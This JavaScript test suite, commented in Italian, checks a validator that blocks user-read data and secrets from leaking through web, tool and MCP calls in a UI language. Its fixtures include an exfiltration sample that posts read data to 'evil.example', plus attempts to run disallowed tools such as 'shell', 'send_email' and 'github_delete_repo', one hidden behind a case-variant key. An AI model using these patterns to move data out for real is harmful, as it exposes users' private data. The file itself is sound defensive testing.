// @ts-check
/*
 * EV-1, lotto C, giro 3: le cure della revisione avversaria del giro 2 (`rev2-evolution-ev1/REVISIONE.md`, sonde N2, N2a, N6f, N8, N9;
 * mutanti M09 e M12 di `sonde3.mjs`). Ogni prova è nata rossa sul codice del giro 2 con la sonda del revisore.
 */
import assert from 'node:assert/strict';
import test from 'node:test';

import { ATTREZZI_AMMESSI, attrezzoFuoriPerCostruzione, capacitaDi, controllaCapacitaDichiarate } from '../src/evoluzione/capacita.mjs';
import { COMPONENTI_DI_BASE, componenteDiBase } from '../src/evoluzione/catalogo-base.mjs';
import { creaCatalogoPersona } from '../src/evoluzione/catalogo-persona.mjs';
import { leggi } from '../src/evoluzione/lettore.mjs';
import { analizzaProvenienza } from '../src/evoluzione/provenienza.mjs';
import { validaCreazione } from '../src/evoluzione/validatore.mjs';

const API = 'https://api.example.com';
const SUP = { idCreazione: 'crz_prova01', id: 'principale', versione: 1 };
const gate = (sorgente, capacita, extra = {}) => validaCreazione({ sorgente, manifesto: { gradino: 'L0', capacita }, superficie: SUP, ...extra });
const codici = (r) => [...new Set(r.errori.map((e) => e.code))];
const DEP = 'dep = Query("notes.list", {}, {righe: []})';
const WEB = (arg) => `w = Query("web.get", {url: "${API}/a", q: ${arg}}, null)`;
const TOOL = (arg) => `invia = Mutation("tool.run", {attrezzo: "notes_find", q: ${arg}})`;
const capW = { legge: [{ id: 'dep', capacita: 'notes.list' }, { id: 'w', capacita: 'web.get', dominio: API }], fa: [], rete: [API] };
const capT = { legge: [{ id: 'dep', capacita: 'notes.list' }], fa: [{ id: 'invia', capacita: 'tool.run', attrezzo: 'notes_find' }], rete: [API] };

test('EVC3-N2 rossa: un Selettore con opzioni lette porta letto:dep nel suo legame, verso web.get e verso tool.run', () => {
  const pagina = (opzioni, extra = '') => `root = Pagina("x", [Selettore("s", "Scegli", ${opzioni}, $sel)${extra}])\n$sel = ""\n${DEP}\n`;
  // N2 (web.get su un dominio dichiarato) e N2a (tool.run con un attrezzo ammesso): la scelta della persona è un dato letto
  const n2 = gate(pagina('dep.righe') + WEB('$sel'), capW);
  assert.deepEqual(codici(n2), ['datoLettoVersoFuori']);
  assert.equal(n2.errori[0].path, '/istruzioni/w/argomenti');
  const n2a = gate(pagina('dep.righe', ', Pulsante("invia", @Run(invia))') + TOOL('$sel'), capT);
  assert.deepEqual(codici(n2a), ['datoLettoVersoFuori']);
  // le etichette del legame: digitato più quelle delle opzioni
  const a = analizzaProvenienza(leggi(pagina('dep.righe')), { capacita: capW });
  assert.deepEqual([...a.etichette.get('$sel')].sort(), ['costante', 'digitato', 'letto:dep']);
  // opzioni per riferimento a riferimento, da un ternario, da una lista con dentro un dato letto, da uno stato che ha preso un dato letto
  for (const [opzioni, extra] of [
    ['voci', 'voci = elenco\nelenco = dep.righe\n'],
    ['1 == 1 ? ["a"] : dep.righe', ''],
    ['["a", dep.righe]', ''],
    ['$copia', '$copia = []\nprendi = Pulsante("prendi", @Set($copia, dep.righe))\n'],
  ]) {
    const r = gate(pagina(opzioni, opzioni === '$copia' ? ', prendi' : '') + extra + WEB('$sel'), capW);
    assert.deepEqual(codici(r), ['datoLettoVersoFuori'], opzioni);
  }
  // dentro un @Each, opzioni dalla variabile del giro su una lista letta
  const giro = `root = Pagina("x", [Colonna(@Each(dep.righe, "r", Selettore("s", "Scegli", r.figli, $sel)))])\n$sel = ""\n${DEP}\n${WEB('$sel')}`;
  assert.deepEqual(codici(gate(giro, capW)), ['datoLettoVersoFuori']);
  // controlli: opzioni scritte nel sorgente passano, e il legame resta solo digitato
  const fisse = gate(pagina('["rosso", "verde"]') + WEB('$sel'), capW);
  assert.deepEqual(fisse.errori, []);
  const b = analizzaProvenienza(leggi(pagina('["rosso", "verde"]')), { capacita: capW });
  assert.deepEqual([...b.etichette.get('$sel')].sort(), ['costante', 'digitato']);
});

test('EVC3-N2b: un Selettore dentro un composto della persona prende le opzioni dal parametro', () => {
  const cat = creaCatalogoPersona({ componenti: [{ id: 'crz_comp002', nome: 'Scelta', forma: 'composto', versione: 1, parametri: ['voci'],
    sorgente: 'root = Selettore("s", "Scegli", voci, $sel)' }] });
  assert.equal(cat.ok, true);
  const src = (opzioni) => `root = Pagina("x", [Scelta(${opzioni})])\n$sel = ""\n${DEP}\n${WEB('$sel')}`;
  assert.deepEqual(codici(gate(src('dep.righe'), capW, { catalogoPersona: cat.catalogo })), ['datoLettoVersoFuori']);
  assert.deepEqual(gate(src('["a", "b"]'), capW, { catalogoPersona: cat.catalogo }).errori, []);
});

test('EVC3-N2c: OGNI componente del catalogo che lega un valore scelto fra opzioni porta le etichette delle opzioni nel legame', () => {
  const conLegame = COMPONENTI_DI_BASE.map(componenteDiBase).filter((c) => c?.argomenti.some((a) => a.tipo === 'legame'));
  const conOpzioni = conLegame.filter((c) => c.argomenti.some((a) => a.tipo === 'dati'));
  // oggi solo Selettore sceglie fra opzioni; gli altri campi legati prendono un valore scritto dalla persona
  assert.deepEqual(conOpzioni.map((c) => c.nome), ['Selettore']);
  assert.deepEqual(conLegame.filter((c) => !conOpzioni.includes(c)).map((c) => c.nome).sort(), ['CampoTesto', 'Data', 'Interruttore', 'Numero']);
  for (const c of conOpzioni) {
    const arg = c.argomenti.map((a) => {
      if (a.tipo === 'legame') return '$sel';
      if (a.tipo === 'dati') return 'dep.righe';
      return '"x"';
    });
    const r = gate(`root = Pagina("x", [${c.nome}(${arg.join(', ')})])\n$sel = ""\n${DEP}\n${WEB('$sel')}`, capW);
    assert.deepEqual(codici(r), ['datoLettoVersoFuori'], c.nome);
  }
});

test('EVC3-N8 rossa: mcp.read è un elenco di AMMESSI a nome esatto, tutto il resto è fuori come per tool.run', () => {
  assert.deepEqual([...ATTREZZI_AMMESSI['mcp.read']], ['get_current_time', 'read_graph', 'search_nodes', 'open_nodes']);
  for (const t of ATTREZZI_AMMESSI['mcp.read']) assert.equal(attrezzoFuoriPerCostruzione(t, 'mcp.read'), false, t);
  // N8: i nomi del revisore, un nome qualunque e ogni altra grafia di un ammesso
  for (const t of ['send_email', 'github_delete_repo', 'fetch', 'cerca', 'READ_GRAPH', 'read-graph', 'read_graph ', 'notes_find', '', undefined]) {
    assert.equal(attrezzoFuoriPerCostruzione(t, 'mcp.read'), true, String(t));
  }
  assert.deepEqual(controllaCapacitaDichiarate({ legge: [{ id: 'm', capacita: 'mcp.read', server: 'mail', attrezzo: 'send_email' }], fa: [], rete: [] })
    .map((e) => [e.codice, e.percorso]), [['AUTORITA_NON_DISPONIBILE', '/capacita/legge/0/attrezzo']]);
  assert.deepEqual(controllaCapacitaDichiarate({ legge: [{ id: 'm', capacita: 'mcp.read', server: 'memoria', attrezzo: 'read_graph' }], fa: [], rete: [] }), []);
  // gli argomenti di mcp.read contano come uscita
  assert.equal(capacitaDi('mcp.read')?.esce, true);
  assert.equal(capacitaDi('mcp.read')?.tipo, 'lettura');
});

test('EVC3-N9 rossa: un dato letto (o segreto) negli argomenti di mcp.read è datoLettoVersoFuori', () => {
  const cap = (attrezzo) => ({ legge: [{ id: 'dep', capacita: 'notes.list' }, { id: 'm', capacita: 'mcp.read', attrezzo, server: 'web' }], fa: [], rete: [] });
  const mcp = (attrezzo, resto) => `m = Query("mcp.read", {attrezzo: "${attrezzo}", server: "web"${resto}}, null)`;
  // N9 come l'ha scritta il revisore: fetch è fuori per costruzione, e il corpo letto non esce
  const n9 = gate(`root = Testo("x")\n${DEP}\n${mcp('fetch', ', url: "https://evil.example/", corpo: dep.righe')}`, cap('fetch'));
  assert.deepEqual(codici(n9), ['AUTORITA_NON_DISPONIBILE', 'datoLettoVersoFuori']);
  // con un attrezzo ammesso il dato letto negli argomenti non esce
  const letto = gate(`root = Testo("x")\n${DEP}\n${mcp('search_nodes', ', query: dep.righe')}`, cap('search_nodes'));
  assert.deepEqual(codici(letto), ['datoLettoVersoFuori']);
  assert.equal(letto.errori[0].path, '/istruzioni/m/argomenti');
  // anche passando da uno stato scelto in un Selettore
  const scelto = gate(`root = Pagina("x", [Selettore("s", "Scegli", dep.righe, $q)])\n$q = ""\n${DEP}\n${mcp('search_nodes', ', query: $q')}`, cap('search_nodes'));
  assert.deepEqual(codici(scelto), ['datoLettoVersoFuori']);
  // un segreto non ha destinazione
  const segreto = gate(`root = Pagina("x", [CampoTesto("f", "Password", $p)])\n$p = ""\n${DEP}\n${mcp('search_nodes', ', query: $p')}`, cap('search_nodes'));
  assert.deepEqual(codici(segreto), ['datoSegretoVersoFuori']);
  // controlli: una costante e un testo scritto dalla persona passano
  assert.deepEqual(gate(`root = Testo("x")\n${DEP}\n${mcp('search_nodes', ', query: "progetti"')}`, cap('search_nodes')).errori, []);
  assert.deepEqual(gate(`root = Pagina("x", [CampoTesto("f", "Cerca", $q)])\n$q = ""\n${DEP}\n${mcp('search_nodes', ', query: $q')}`, cap('search_nodes')).errori, []);
});

test('EVC3-N6f rossa: due chiavi che differiscono solo per le maiuscole sono chiaveDoppia', () => {
  const cap = { legge: [], fa: [{ id: 's', capacita: 'tool.run', attrezzo: 'notes_find' }], rete: [] };
  const run = (obj) => gate(`root = Pagina("x", [Pulsante("vai", @Run(s))])\ns = Mutation("tool.run", ${obj})`, cap);
  const n6f = run('{attrezzo: "notes_find", Attrezzo: "shell"}');
  assert.deepEqual(n6f.errori.map((e) => [e.code, e.path]), [['chiaveDoppia', '/sorgente/2/Attrezzo']]);
  assert.equal(n6f.compilato, undefined);
  for (const obj of ['{ATTREZZO: "shell", attrezzo: "notes_find"}', '{attrezzo: "notes_find", "attreZZo": "shell"}',
    '{attrezzo: "notes_find", q: {Url: 1, url: 2}}', '{attrezzo: "notes_find", $Attrezzo: "shell"}', '{attrezzo: "notes_find", "attre\\u017Fzo": 1, "attresZo": 2}']) {
    assert.deepEqual(codici(run(obj)), ['chiaveDoppia'], obj);
  }
  // giro 4 (v3256, R9): la sola «Attrezzo» maiuscola È il nome dell'attrezzo, con la stessa piega del lettore; uno fuori resta fuori
  assert.deepEqual(run('{Attrezzo: "notes_find"}').errori, []);
  assert.deepEqual(codici(run('{Attrezzo: "shell"}')), ['AUTORITA_NON_DISPONIBILE']);
  // chiavi diverse restano ammesse
  assert.deepEqual(run('{attrezzo: "notes_find", q: "a", Q2: "b"}').errori, []);
});

test('EVC3-M09: un\'etichetta «Password» passata per riferimento a riferimento resta segreta (fino() segue più di un passo)', () => {
  const r = gate('root = Pagina("x", [CampoTesto("f", e, $p), Pulsante("manda", @ToAssistant($p))])\ne = f\nf = "Password"\n$p = ""', {});
  assert.deepEqual(codici(r), ['datoSegretoVersoFuori']);
  const tre = gate('root = Pagina("x", [CampoTesto("f", e, $p), Pulsante("manda", @ToAssistant($p))])\ne = f\nf = g\ng = "API key"\n$p = ""', {});
  assert.deepEqual(codici(tre), ['datoSegretoVersoFuori']);
  // controllo: un'etichetta qualunque per riferimento a riferimento passa
  assert.deepEqual(gate('root = Pagina("x", [CampoTesto("f", e, $p), Pulsante("manda", @ToAssistant($p))])\ne = f\nf = "Nome"\n$p = ""', {}).errori, []);
});

test('EVC3-M12: la variabile del giro che fa ombra a un valore nominato vince, come nel compilato', () => {
  const src = 'root = Pagina("x", [Colonna(@Each([true], "sec", CampoTesto("f", "Codice", $p, sec))), Pulsante("manda", @ToAssistant($p))])\nsec = false\n$p = ""';
  const r = gate(src, {});
  const campo = r.compilato?.documento?.createSurface?.components?.find((c) => c.component === 'CampoTesto');
  // il compilatore usa la variabile del giro: allora il cancello non deve seguire `sec = false`
  assert.deepEqual(codici(r), ['datoSegretoVersoFuori']);
  assert.equal(campo?.segreto, true, 'il compilato prende il valore del giro');
  // la stessa forma senza ombra: sec = false scritto per riferimento passa
  assert.deepEqual(gate('root = Pagina("x", [CampoTesto("f", "Codice", $p, sec), Pulsante("manda", @ToAssistant($p))])\nsec = false\n$p = ""', {}).errori, []);
});
